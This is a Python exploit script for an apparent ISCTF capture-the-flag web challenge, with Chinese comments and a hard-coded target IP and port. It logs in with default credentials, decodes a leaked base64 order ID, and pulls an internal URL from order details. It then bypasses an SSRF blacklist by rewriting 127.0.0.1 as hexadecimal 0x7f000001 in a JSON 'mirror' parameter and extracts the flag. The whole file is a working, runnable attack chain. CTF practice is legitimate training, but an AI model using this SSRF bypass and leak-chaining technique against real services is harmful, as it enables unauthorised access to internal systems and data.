import base64
import json
import re
import http.client
import urllib.parse

HOST = "110.42.47.164"
PORT = 32200
TARGET = f"http://{HOST}:{PORT}/"

USERNAME = "admin"
PASSWORD = "123456"


def _conn(timeout=30):
    return http.client.HTTPConnection(HOST, PORT, timeout=timeout)


def post_form(path, data, cookie=None):
    body = urllib.parse.urlencode(data).encode()
    headers = {
        "Host": f"{HOST}:{PORT}",
        "User-Agent": "Mozilla/5.0",
        "Content-Type": "application/x-www-form-urlencoded",
        "Content-Length": str(len(body)),
        "Connection": "close",
    }
    if cookie:
        headers["Cookie"] = cookie
    c = _conn()
    c.request("POST", path, body=body, headers=headers)
    r = c.getresponse()
    data = r.read()
    hdrs = dict(r.getheaders())
    c.close()
    return r.status, hdrs, data


def post_json(path, obj, cookie=None):
    """必须是 JSON：mirror 参数只在 application/json 分支被解析。"""
    body = json.dumps(obj).encode()
    headers = {
        "Host": f"{HOST}:{PORT}",
        "User-Agent": "Mozilla/5.0",
        "Content-Type": "application/json",
        "Content-Length": str(len(body)),
        "Connection": "close",
    }
    if cookie:
        headers["Cookie"] = cookie
    c = _conn()
    c.request("POST", path, body=body, headers=headers)
    r = c.getresponse()
    data = r.read()
    hdrs = dict(r.getheaders())
    c.close()
    return r.status, hdrs, data


def get(path, cookie=None):
    headers = {
        "Host": f"{HOST}:{PORT}",
        "User-Agent": "Mozilla/5.0",
        "Connection": "close",
    }
    if cookie:
        headers["Cookie"] = cookie
    c = _conn()
    c.request("GET", path, headers=headers)
    r = c.getresponse()
    data = r.read()
    hdrs = dict(r.getheaders())
    c.close()
    return r.status, hdrs, data


def txt(b):
    return b.decode("utf-8", "replace")


def main():
    # 1) 登录，拿 Flask 签名 session（payload 只有 {"user": "<name>"}）
    st, hd, _ = post_form("/login", {"username": USERNAME, "password": PASSWORD})
    assert st == 302, f"login failed: {st}"
    cookie = hd["Set-Cookie"].split(";")[0]
    print(f"[1] login ok -> {cookie}")

    # 2) 导出账单，响应里泄露一个 base64 的订单 context
    st, _, bd = post_form("/api/export", {}, cookie=cookie)
    result = json.loads(txt(bd))
    context = result["context"]
    order_id = base64.b64decode(context).decode().split(":", 1)[1]
    print(f"[2] context = {context}")
    print(f"    decoded = order:{order_id}")

    # 3) 用订单 ID 取详情，remark 被打码，但泄露了内网渲染服务的 receipt_ref
    st, _, bd = get(f"/api/order/{order_id}", cookie=cookie)
    order = json.loads(txt(bd))
    receipt_ref = order["receipt_ref"]
    print(f"[3] receipt_ref = {receipt_ref}")
    print(f"    remark = {order['remark']}")

    # 4) 黑名单只挡了字面量 127.0.0.1 / localhost，十六进制写法的同地址直接放行
    bypass = receipt_ref.replace("127.0.0.1", "0x7f000001")
    print(f"[4] bypass url = {bypass}")
    st, _, bd = post_json("/api/export", {"mirror": bypass}, cookie=cookie)
    response = json.loads(txt(bd))
    print(f"    status = {response['mirror_result']['status']}")
    print(f"    body   = {response['mirror_result']['body'].strip()}")

    flag = re.search(r"ISCTF\{[^}]+\}", response["mirror_result"]["body"]).group(0)
    print(f"\n[+] FLAG = {flag}")
    return flag


if __name__ == "__main__":
    main()
